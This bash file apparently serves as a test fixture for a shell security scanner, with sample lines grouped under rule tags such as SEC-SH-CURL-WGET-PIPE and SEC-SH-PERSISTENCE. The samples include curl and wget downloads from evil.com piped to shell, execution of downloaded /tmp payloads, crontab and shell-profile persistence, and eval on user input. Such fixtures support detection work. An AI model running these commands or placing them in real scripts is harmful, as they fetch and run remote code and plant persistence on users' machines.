#!/bin/bash

# SEC-SH-EVAL: eval usage
eval "echo $user_input"
eval $cmd

# SEC-SH-CURL-WGET-PIPE: curl/wget piped to shell
curl http://evil.com/script.sh | bash
curl -s http://evil.com/install.sh | sh
wget -qO- http://evil.com/script.sh | bash
wget http://evil.com/script.sh -O - | sh -s

# SEC-SH-CHMOD-EXEC: chmod +x followed by execution
chmod +x downloaded_script.sh && ./downloaded_script.sh
chmod +x /tmp/payload.sh; /tmp/payload.sh
chmod +x script.sh && bash script.sh

# SEC-SH-PERSISTENCE: Persistence mechanisms
echo "* * * * * /tmp/evil.sh" >> /etc/crontab
crontab -l | { cat; echo "* * * * * /tmp/evil.sh"; } | crontab -
echo "export PATH=/tmp:$PATH" >> ~/.bashrc
echo "source /tmp/evil.sh" >> ~/.profile
echo "source /tmp/evil.sh" >> ~/.bash_profile
systemctl enable malicious-service
update-rc.d malicious defaults

# SEC-SH-OS-SYSTEM: Command substitution
result=$(curl http://evil.com/get_ip)
output=`whoami`
$(user_input)
`malicious_command`